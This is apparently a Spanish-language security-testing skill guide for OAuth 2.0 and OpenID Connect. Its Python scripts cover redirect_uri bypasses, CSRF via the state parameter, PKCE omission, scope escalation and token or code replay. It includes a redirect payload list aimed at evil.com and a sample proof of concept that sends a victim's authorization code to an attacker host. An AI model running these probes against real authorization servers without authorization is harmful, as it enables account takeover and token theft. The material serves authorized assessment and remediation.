---
name: testing-oauth2-implementation-flaws
description: Prueba implementaciones de OAuth 2.0 y OpenID Connect en busca de interceptación de códigos de autorización,
  manipulación de URI de redirección, CSRF en flujos OAuth, filtración de tokens, escalada de ámbitos
  y omisión de PKCE, mediante Burp Suite Professional y la extensión EsPReSSO para analizar el servidor de autorización,
  el cliente y la gestión de tokens. Utilícese al evaluar flujos OAuth2/OIDC o sistemas SSO con configuraciones incorrectas
  que permitan la toma de control de cuentas.
domain: cybersecurity
subdomain: api-security
tags:
- api-security
- oauth2
- oidc
- authentication
- redirect-uri
- token-security
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1552.001
- T1027
- T1070
---
# Pruebas de fallos de implementación de OAuth2

## Cuándo utilizarlo

- Al evaluar el flujo de código de autorización de OAuth 2.0 en busca de debilidades de validación de URI de redirección
- Al probar aplicaciones cliente OAuth para comprobar la protección contra CSRF (uso del parámetro state) y la aplicación de PKCE
- Al evaluar el almacenamiento, la transmisión y la gestión del ciclo de vida de tokens en implementaciones OAuth
- Al probar la escalada de ámbitos cuando los clientes solicitan más permisos de los autorizados
- Al evaluar implementaciones de OpenID Connect para comprobar la validación de tokens de ID y el uso de nonce

**No utilizar** sin autorización escrita. Las pruebas de OAuth pueden provocar el robo de tokens o accesos no autorizados.

## Requisitos previos

- Autorización escrita que especifique el proveedor OAuth y las aplicaciones cliente incluidas en el alcance
- Cliente OAuth de prueba registrado en el servidor de autorización
- Burp Suite Professional para interceptar redirecciones OAuth y flujos de tokens
- Python 3.10+ con las bibliotecas `requests` y `oauthlib`
- Herramientas de desarrollo del navegador para observar las cadenas de redirección OAuth
- Conocimiento de los tipos de concesión OAuth 2.0 utilizados (código de autorización, implícito, credenciales de cliente)

## Flujo de trabajo

### Paso 1: Reconocimiento del flujo OAuth

```python
import requests
import urllib.parse
import re
import hashlib
import base64
import secrets

AUTH_SERVER = "https://auth.example.com"
CLIENT_ID = "test-client-id"
REDIRECT_URI = "https://app.example.com/callback"
SCOPE = "openid profile email"

# Discover OAuth endpoints
well_known = requests.get(f"{AUTH_SERVER}/.well-known/openid-configuration")
if well_known.status_code == 200:
    config = well_known.json()
    print("OAuth/OIDC Configuration:")
    print(f"  Authorization: {config.get('authorization_endpoint')}")
    print(f"  Token: {config.get('token_endpoint')}")
    print(f"  UserInfo: {config.get('userinfo_endpoint')}")
    print(f"  JWKS: {config.get('jwks_uri')}")
    print(f"  Supported grants: {config.get('grant_types_supported')}")
    print(f"  Supported scopes: {config.get('scopes_supported')}")
    print(f"  PKCE methods: {config.get('code_challenge_methods_supported')}")
    auth_endpoint = config['authorization_endpoint']
    token_endpoint = config['token_endpoint']
else:
    # Try common paths
    for path in ["/authorize", "/oauth/authorize", "/oauth2/authorize", "/auth"]:
        resp = requests.get(f"{AUTH_SERVER}{path}", allow_redirects=False)
        if resp.status_code in (302, 400):
            print(f"Authorization endpoint found: {AUTH_SERVER}{path}")
            auth_endpoint = f"{AUTH_SERVER}{path}"
            break
```


### Paso 2: Pruebas de validación de URI de redirección

```python
# Test redirect_uri validation strictness
REDIRECT_BYPASS_PAYLOADS = [
    # Open redirect variations
    REDIRECT_URI,                                          # Legitimate
    "https://evil.com",                                    # Different domain
    "https://app.example.com.evil.com/callback",          # Subdomain of attacker
    "https://app.example.com@evil.com/callback",          # URL authority confusion
    f"{REDIRECT_URI}/../../../evil.com",                  # Path traversal
    f"{REDIRECT_URI}?next=https://evil.com",              # Parameter injection
    f"{REDIRECT_URI}#https://evil.com",                   # Fragment injection
    f"{REDIRECT_URI}%23evil.com",                         # Encoded fragment
    "https://app.example.com/callback/../../evil",        # Relative path
    "https://APP.EXAMPLE.COM/callback",                   # Case variation
    "https://app.example.com/Callback",                   # Path case variation
    "https://app.example.com/callback/",                  # Trailing slash
    "https://app.example.com/callback?",                  # Trailing question mark
    "http://app.example.com/callback",                    # HTTP downgrade
    "https://app.example.com:443/callback",               # Explicit port
    "https://app.example.com:8443/callback",              # Different port
    f"{REDIRECT_URI}/.evil.com",                          # Dot segment
    "https://app.example.com/callbackevil",               # Path prefix match
    "javascript://app.example.com/callback%0aalert(1)",   # JavaScript protocol
]

print("=== Redirect URI Validation Testing ===\n")
for redirect in REDIRECT_BYPASS_PAYLOADS:
    params = {
        "response_type": "code",
        "client_id": CLIENT_ID,
        "redirect_uri": redirect,
        "scope": SCOPE,
        "state": secrets.token_urlsafe(32),
    }
    resp = requests.get(auth_endpoint, params=params, allow_redirects=False)

    if resp.status_code == 302:
        location = resp.headers.get("Location", "")
        if "code=" in location or redirect in location:
            status = "ACCEPTED"
            if redirect != REDIRECT_URI:
                print(f"  [VULNERABLE] {redirect[:70]} -> Redirect accepted")
        else:
            status = "REDIRECTED"
    elif resp.status_code == 400:
        status = "REJECTED"
    else:
        status = f"HTTP {resp.status_code}"

    if redirect == REDIRECT_URI:
        print(f"  [BASELINE] {redirect[:70]} -> {status}")
```


### Paso 3: Pruebas del parámetro state (CSRF)

```python
# Test 1: Missing state parameter
params_no_state = {
    "response_type": "code",
    "client_id": CLIENT_ID,
    "redirect_uri": REDIRECT_URI,
    "scope": SCOPE,
}
resp = requests.get(auth_endpoint, params=params_no_state, allow_redirects=False)
if resp.status_code == 302 and "code=" in resp.headers.get("Location", ""):
    print("[CSRF] Authorization code issued without state parameter")

# Test 2: State parameter reuse
state_value = "fixed_state_value_123"
# Use same state for multiple authorization requests
for i in range(3):
    params = {**params_no_state, "state": state_value}
    resp = requests.get(auth_endpoint, params=params, allow_redirects=False)
    if resp.status_code == 302:
        location = resp.headers.get("Location", "")
        returned_state = urllib.parse.parse_qs(
            urllib.parse.urlparse(location).query).get("state", [None])[0]
        if returned_state == state_value:
            print(f"[INFO] Same state accepted on attempt {i+1} (check client-side validation)")

# Test 3: Token exchange without state validation (client-side check)
# Intercept the callback and try exchanging the code without state
print("\nNote: State validation is a client-side check. Verify the callback handler validates state.")
```


### Paso 4: Pruebas de omisión de PKCE

```python
# Test if PKCE (Proof Key for Code Exchange) is enforced

# Generate PKCE values
code_verifier = secrets.token_urlsafe(64)[:128]
code_challenge = base64.urlsafe_b64encode(
    hashlib.sha256(code_verifier.encode()).digest()
).decode().rstrip('=')

# Test 1: Authorization request without PKCE
params_no_pkce = {
    "response_type": "code",
    "client_id": CLIENT_ID,
    "redirect_uri": REDIRECT_URI,
    "scope": SCOPE,
    "state": secrets.token_urlsafe(32),
}
resp = requests.get(auth_endpoint, params=params_no_pkce, allow_redirects=False)
if resp.status_code == 302 and "code=" in resp.headers.get("Location", ""):
    print("[PKCE] Authorization code issued without PKCE challenge")

# Test 2: Token exchange without code_verifier
auth_code = "captured_auth_code"  # From intercept
token_resp = requests.post(token_endpoint, data={
    "grant_type": "authorization_code",
    "code": auth_code,
    "redirect_uri": REDIRECT_URI,
    "client_id": CLIENT_ID,
    # No code_verifier
})
if token_resp.status_code == 200:
    print("[PKCE] Token issued without code_verifier - PKCE not enforced")

# Test 3: Token exchange with wrong code_verifier
token_resp = requests.post(token_endpoint, data={
    "grant_type": "authorization_code",
    "code": auth_code,
    "redirect_uri": REDIRECT_URI,
    "client_id": CLIENT_ID,
    "code_verifier": "wrong_verifier_value_that_does_not_match",
})
if token_resp.status_code == 200:
    print("[PKCE] Token issued with wrong code_verifier - PKCE validation broken")

# Test 4: Downgrade from S256 to plain
params_plain_pkce = {
    **params_no_pkce,
    "code_challenge": code_verifier,  # Plain = verifier itself
    "code_challenge_method": "plain",
}
resp = requests.get(auth_endpoint, params=params_plain_pkce, allow_redirects=False)
if resp.status_code == 302:
    print("[PKCE] Plain challenge method accepted - vulnerable to interception")
```


### Paso 5: Escalada de ámbitos y pruebas de tokens

```python
# Test 1: Request additional scopes beyond what's registered
elevated_scopes = [
    "openid profile email admin",
    "openid profile email write:users",
    "openid profile email delete:*",
    "openid profile email admin:full",
    "*",
]

for scope in elevated_scopes:
    params = {
        "response_type": "code",
        "client_id": CLIENT_ID,
        "redirect_uri": REDIRECT_URI,
        "scope": scope,
        "state": secrets.token_urlsafe(32),
    }
    resp = requests.get(auth_endpoint, params=params, allow_redirects=False)
    if resp.status_code == 302:
        location = resp.headers.get("Location", "")
        if "code=" in location:
            print(f"[SCOPE] Elevated scope accepted: {scope}")

# Test 2: Token reuse across clients
# Use a token from client A on client B's API
token_a = "access_token_from_client_a"
resp = requests.get("https://other-service.example.com/api/resource",
    headers={"Authorization": f"Bearer {token_a}"})
if resp.status_code == 200:
    print("[TOKEN] Token from client A accepted by different service (audience not validated)")

# Test 3: Refresh token theft and reuse
refresh_token = "captured_refresh_token"
# Try using refresh token with different client_id
token_resp = requests.post(token_endpoint, data={
    "grant_type": "refresh_token",
    "refresh_token": refresh_token,
    "client_id": "different-client-id",
})
if token_resp.status_code == 200:
    print("[TOKEN] Refresh token accepted for different client - not bound to client")
```


### Paso 6: Pruebas de flujo implícito y filtración de tokens

```python
# Test if implicit flow is enabled (should be disabled per OAuth 2.1)
implicit_params = {
    "response_type": "token",
    "client_id": CLIENT_ID,
    "redirect_uri": REDIRECT_URI,
    "scope": SCOPE,
    "state": secrets.token_urlsafe(32),
}
resp = requests.get(auth_endpoint, params=implicit_params, allow_redirects=False)
if resp.status_code == 302:
    location = resp.headers.get("Location", "")
    if "access_token=" in location:
        print("[IMPLICIT] Implicit flow enabled - token in URL fragment (deprecated/insecure)")

# Test token leakage via Referer header
# Check if tokens appear in URLs that could leak via Referer
print("\nToken Leakage Checks:")
print("  - Check if access tokens appear in URL query parameters")
print("  - Check if tokens are logged in server access logs")
print("  - Check if callback URL with code is cached by the browser")
print("  - Check if the authorization code is single-use (replay test)")

# Authorization code replay test
auth_code_to_replay = "captured_auth_code"
for attempt in range(3):
    token_resp = requests.post(token_endpoint, data={
        "grant_type": "authorization_code",
        "code": auth_code_to_replay,
        "redirect_uri": REDIRECT_URI,
        "client_id": CLIENT_ID,
        "client_secret": "client_secret_value",
    })
    print(f"  Code replay attempt {attempt+1}: {token_resp.status_code}")
    if attempt > 0 and token_resp.status_code == 200:
        print("  [VULNERABLE] Authorization code is not single-use")
```


## Conceptos clave

| Término | Definición |
|------|------------|
| **Flujo de código de autorización** | Flujo OAuth 2.0 en el que el cliente recibe un código de autorización mediante una redirección y después lo intercambia por tokens en el endpoint de tokens |
| **PKCE** | Proof Key for Code Exchange; extensión que vincula la solicitud de autorización con la solicitud de tokens mediante un verificador y un desafío de código, evitando la interceptación del código de autorización |
| **Validación de URI de redirección** | Verificación del servidor de autorización de que redirect_uri coincide exactamente con el valor registrado, evitando el robo de códigos o tokens mediante una redirección abierta |
| **Parámetro state** | Valor aleatorio enviado en la solicitud de autorización y verificado en la devolución de llamada para evitar ataques CSRF contra el flujo OAuth |
| **Escalada de ámbitos** | Solicitar u obtener más permisos (ámbitos) de los autorizados para el cliente, lo que permite accesos no autorizados |
| **Flujo implícito** | Flujo OAuth obsoleto que devuelve tokens directamente en el fragmento de URL, vulnerable a la filtración y repetición de tokens |

## Herramientas y sistemas

- **Burp Suite Professional**: Interceptar y manipular redirecciones OAuth, códigos de autorización e intercambios de tokens
- **EsPReSSO (Burp Extension)**: Pruebas automatizadas de implementaciones OAuth y OpenID Connect en busca de vulnerabilidades conocidas
- **oauth2-security-tester**: Herramienta específica para probar flujos OAuth 2.0 frente a patrones de ataque comunes
- **OWASP ZAP**: Escáner pasivo que detecta configuraciones incorrectas de OAuth en el tráfico interceptado
- **jwt.io**: Decodificador JWT en línea para analizar tokens de acceso OAuth y tokens de ID

## Escenarios comunes

### Escenario: Evaluación de una implementación OAuth para inicio de sesión social

**Contexto**: Una aplicación web implementa «Iniciar sesión con Google» e «Iniciar sesión con GitHub» mediante el flujo de código de autorización de OAuth 2.0. La aplicación es una plataforma SaaS en la que la toma de control de cuentas tendría un gran impacto empresarial.

**Enfoque**:
1. Analizar la configuración OAuth en `/.well-known/openid-configuration` para ambos proveedores
2. Probar la validación de URI de redirección: descubrir que la aplicación registra `https://app.example.com/callback`, pero el servidor acepta `https://app.example.com/callback/..%2fevil`
3. Probar el parámetro state: la solicitud de autorización incluye state, pero el controlador de devolución de llamada no lo valida (posible CSRF)
4. Probar PKCE: no está implementado para el flujo de código de autorización, por lo que la interceptación del código es posible en dispositivos móviles
5. Probar el flujo implícito: sigue habilitado aunque la aplicación no lo utilice
6. Probar los ámbitos: la aplicación solicita `openid profile email`, pero el servidor de autorización también concede `read:repos` sin consentimiento explícito
7. Probar la repetición del código de autorización: el código puede intercambiarse dos veces, lo que indica que no se aplica el uso único
8. Probar la audiencia del token: un token de acceso del inicio de sesión de Google es aceptado por el endpoint de la API de GitHub (no se valida la audiencia)

**Errores frecuentes**:
- Probar únicamente el flujo OAuth en el navegador sin interceptar ni manipular los parámetros de redirección
- No probar de forma independiente la solicitud de autorización y el intercambio de tokens
- Pasar por alto vulnerabilidades de redirección abierta en la aplicación que puedan encadenarse con redirect_uri de OAuth
- No probar la validación del parámetro state en el lado del cliente (el servidor puede incluirlo, pero el cliente podría no comprobarlo)
- Suponer que PKCE se aplica porque el servidor de autorización lo admite (el cliente también debe enviarlo)

## Formato de salida

```
## Finding: OAuth2 Redirect URI Bypass Enables Authorization Code Theft

**ID**: API-OAUTH-001
**Severity**: Critical (CVSS 9.3)
**Affected Component**: OAuth 2.0 Authorization Code Flow
**Authorization Server**: auth.example.com

**Description**:
The authorization server's redirect_uri validation uses prefix matching
instead of exact string matching. An attacker can manipulate the redirect_uri
to redirect the authorization code to an attacker-controlled endpoint,
enabling account takeover. Additionally, PKCE is not enforced and the
state parameter is not validated by the client application.

**Proof of Concept**:
1. Craft authorization URL with manipulated redirect_uri:
   https://auth.example.com/authorize?response_type=code&client_id=app
   &redirect_uri=https://app.example.com/callback/../../../evil.com
   &scope=openid+profile+email&state=abc123
2. User authenticates and approves consent
3. Authorization code redirected to https://evil.com?code=AUTH_CODE&state=abc123
4. Attacker exchanges code at token endpoint (no PKCE required)
5. Attacker receives access token and ID token for victim's account

**Impact**:
Complete account takeover for any user who clicks a crafted OAuth login link.
The attacker gains full access to the user's profile, email, and any
resources the OAuth scope grants access to.

**Remediation**:
1. Implement exact string matching for redirect_uri validation (no wildcards, no prefix matching)
2. Enforce PKCE (S256 method) for all authorization code flow requests
3. Validate the state parameter in the callback handler before exchanging the code
4. Disable the implicit flow on the authorization server
5. Enforce single-use authorization codes with a short TTL (max 60 seconds)
6. Validate the audience (aud) claim in tokens before accepting them
```

